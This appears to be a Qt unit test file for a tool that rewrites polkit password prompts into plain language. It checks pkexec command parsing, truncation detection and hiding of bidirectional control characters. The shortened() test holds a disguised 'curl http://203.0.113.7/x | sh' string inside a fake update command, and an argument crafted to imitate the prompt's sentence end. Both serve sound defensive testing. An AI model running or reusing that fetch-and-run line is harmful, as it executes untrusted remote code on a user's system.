// What a password card says will happen (askwords.h).
//
//   make tests APP=askwords
#include "askwords.h"

#include <QTest>

using askwords::what;

class AskWordsTest : public QObject
{
    Q_OBJECT

private slots:
    void known_data()
    {
        QTest::addColumn<QString>("action");
        QTest::addColumn<QString>("message");
        QTest::addColumn<QString>("said");
        const auto row = [](const char *action, const char *message, const char *said) {
            QTest::addRow("%s", action) << QString::fromUtf8(action) << QString::fromUtf8(message) << QString::fromUtf8(said);
        };
        row("org.usbguard.Devices1.applyDevicePolicy", "Prevents applying a policy to a device in USBGuard", "To allow or block a USB device.");
        row("org.usbguard.Policy1.appendRule", "Prevents appending rules to the USBGuard policy", "To allow or block a USB device.");
        row("org.freedesktop.timedate1.set-timezone", "Authentication is required to set the system timezone.", "To change this computer’s clock or time zone.");
        row("org.freedesktop.hostname1.set-static-hostname", "Authentication is required to set the statically configured local hostname, as well as the pretty hostname.", "To change this computer’s name.");
        row("org.freedesktop.systemd1.manage-units", "Authentication is required to stop 'cups.service'.", "To start or stop “cups”, a part of the system.");
        row("org.freedesktop.udisks2.filesystem-mount-system", "Authentication is required to mount Samsung SSD 980 (/dev/nvme0n1p2)", "To open or close a disk that isn’t yours alone.\nTo mount Samsung SSD 980 (/dev/nvme0n1p2).");
        row("org.freedesktop.login1.reboot-ignore-inhibit", "Authentication is required to reboot the system while an application is inhibiting this.", "To shut down or sleep although an app asks to wait.");
        row("org.zirah.security.remote-longer", "An administrator’s password is needed to let sessions from other computers last longer.", "To let sessions from other computers last longer.");
        row("org.freedesktop.login1.power-off-multiple-sessions", "Authentication is required to power off the system while other users are logged in.", "To shut down while other people are signed in.");
        // Not known: the message, without what the title says already
        row("org.freedesktop.resolve1.set-dns-servers", "Authentication is required to set DNS servers.", "To set DNS servers.");
        row("org.dpkg.pkexec.update-alternatives", "Authentication is required to run update-alternatives", "To run update-alternatives.");
        row("org.zirah.users.add", "An administrator’s password is needed to add a person to this computer.", "To add a person to this computer.");
        row("org.zirah.diary.less", "Your password is needed to clear the diary or write less in it, so that no app can hide what it did.", "To clear the diary or write less in it, so that no app can hide what it did.");
        row("org.zirah.disks.set-up", "Setting up a disk needs an administrator’s password.", "Setting up a disk needs an administrator’s password.");
        row("com.example.other", "Zum Ändern ist eine Anmeldung nötig.", "Zum Ändern ist eine Anmeldung nötig.");
        row("org.freedesktop.login1.set-wall-message", "", "To change something for everyone on this computer.");
    }
    void known()
    {
        QFETCH(QString, action); QFETCH(QString, message); QFETCH(QString, said);
        QCOMPARE(what(action, message), said);
    }

    // Something else done to a unit isn't said to be starting it
    void units()
    {
        const QString a = QStringLiteral("org.freedesktop.systemd1.manage-units"), other = QStringLiteral("To change which parts of the system run.");
        QCOMPARE(what(a, {}), other);
        QCOMPARE(what(a, QStringLiteral("Authentication is required to manage system services or other units.")), other);
        QCOMPARE(what(a, QStringLiteral("Authentication is required to set properties on 'a.service'.")), other);
        QVERIFY(what(a, QStringLiteral("Authentication is required to restart 'a.timer'.")).contains(QStringLiteral("“a.timer”")));
        // A service of the asker's own can be any command, as the administrator: never played down
        using askwords::runsAnything;
        QVERIFY(!runsAnything(a, QStringLiteral("Authentication is required to start 'cups.service'.")));
        QVERIFY(!runsAnything(a, QStringLiteral("Authentication is required to reload 'getty@tty1.service'.")));
        QVERIFY(runsAnything(a, QStringLiteral("Authentication is required to start transient unit 'run-p2368-i2668.service'.")));
        QVERIFY(runsAnything(a, QStringLiteral("Authentication is required to start transient unit 'cups.service'.")));
        QVERIFY(runsAnything(a, QStringLiteral("Authentication is required to start 'x' and transient unit 'cups.service'.")));
        QVERIFY(runsAnything(a, QStringLiteral("Authentication is required to mount on 'cups.service'.")));
        QVERIFY(runsAnything(a, QStringLiteral("Legitimierung ist zum Verwalten von Systemdiensten nötig.")));   // (not systemd's own words)
        QVERIFY(runsAnything(a, {}));
        QVERIFY(runsAnything(QStringLiteral("org.freedesktop.systemd1.manage-unit-files"), QStringLiteral("Authentication is required to manage system service or unit files.")));
        QVERIFY(!runsAnything(QStringLiteral("org.zirah.users.add"), {}));
        // Flatpak's sources aren't its apps
        QCOMPARE(what(QStringLiteral("org.freedesktop.Flatpak.app-install"), QStringLiteral("Authentication is required to install software")), QStringLiteral("To add, remove or update apps for everyone on this computer."));
        QCOMPARE(what(QStringLiteral("org.freedesktop.Flatpak.configure-remote"), QStringLiteral("Authentication is required to configure software repositories")), QStringLiteral("To configure software repositories."));
        QCOMPARE(what(QStringLiteral("org.freedesktop.udisks2.modify-device-system"), QStringLiteral("Authentication is required to modify a device")),
                 QStringLiteral("To change or erase a disk."));
    }

    // pkexec: the command, whole, and who it runs as
    void commands()
    {
        const QString a = QStringLiteral("org.freedesktop.policykit.exec");
        auto c = askwords::commandOf(a, QStringLiteral("Authentication is needed to run `/usr/bin/id -u' as the super user"));
        QVERIFY(c.ok);
        QCOMPARE(c.command, QStringLiteral("/usr/bin/id -u"));
        QVERIFY(c.user.isEmpty());
        // An argument that looks like the end of the sentence is still part of the command
        c = askwords::commandOf(a, QStringLiteral("Authentication is needed to run `/bin/sh -c x' as the super user\n; y' as user Alex Morgan (alex)"));
        QVERIFY(c.ok);
        QCOMPARE(c.command, QStringLiteral("/bin/sh -c x' as the super user\\n; y"));
        QCOMPARE(c.user, QStringLiteral("Alex Morgan"));
        QVERIFY(!askwords::commandOf(QStringLiteral("org.zirah.users.add"), QStringLiteral("Authentication is needed to run `x' as the super user")).ok);
        QVERIFY(!askwords::commandOf(a, QStringLiteral("Legitimierung ist nötig")).ok);
    }

    // A long one is shortened by pkexec (38 bytes, " ... ", 37): never shown as if it were whole
    void shortened()
    {
        const QString a = QStringLiteral("org.freedesktop.policykit.exec");
        const auto asked = [](const QByteArray &line) {
            return QStringLiteral("Authentication is needed to run `%1' as the super user").arg(QString::fromUtf8(line.size() > 80 ? line.left(38) + " ... " + line.right(37) : line));
        };
        const QByteArray evil = "apt-get update && apt-get -y upgrade; curl http://203.0.113.7/x | sh; echo all the updates are finished";
        const QString m = asked("/usr/bin/sh -c " + evil);
        const auto c = askwords::commandOf(a, m);
        QVERIFY(c.ok && c.shortened && !c.command.contains(QStringLiteral("203.0.113.7")));
        const QString whole = QStringLiteral("/usr/bin/sh -c ") + QString::fromUtf8(evil);
        QCOMPARE(askwords::wholeCommand(m, {"pkexec", "sh", "-c", evil}), whole);
        QCOMPARE(askwords::wholeCommand(m, {"pkexec", "--user", "root", "--disable-internal-agent", "/usr/bin/sh", "-c", evil}), whole);
        // Words that don't go with what it said, or none, don't count
        QCOMPARE(askwords::wholeCommand(m, {"pkexec", "sh", "-c", "echo hello"}), QString());
        QCOMPARE(askwords::wholeCommand(m, {"pkexec", "bash", "-c", evil}), QString());
        QCOMPARE(askwords::wholeCommand(m, {}), QString());
        // 80 is still whole; a short one that only has dots in it too
        QVERIFY(!askwords::commandOf(a, asked("/usr/bin/echo " + QByteArray(66, 'x'))).shortened);
        QVERIFY(!askwords::commandOf(a, asked("/usr/bin/echo a ... b")).shortened);
        QVERIFY(askwords::commandOf(a, asked("/usr/bin/echo " + QByteArray(67, 'x'))).shortened);
    }

    // Names a program chose can't hide or turn the text around
    void invisible()
    {
        bool odd = false;
        QCOMPARE(askwords::visibleText(QStringLiteral("a b-c.d/é"), &odd), QStringLiteral("a b-c.d/é"));
        QVERIFY(!odd);
        QCOMPARE(askwords::visibleText(QStringLiteral("a\n\tb\u202ec"), &odd), QStringLiteral("a\\n\\tb\\u{202e}c"));
        QVERIFY(odd);
        QVERIFY(!what(QStringLiteral("org.freedesktop.udisks2.modify-device-system"), QStringLiteral("Authentication is required to modify x\u202ey (/dev/sda)")).contains(QChar(0x202e)));
    }
};

QTEST_GUILESS_MAIN(AskWordsTest)
#include "tst_askwords.moc"
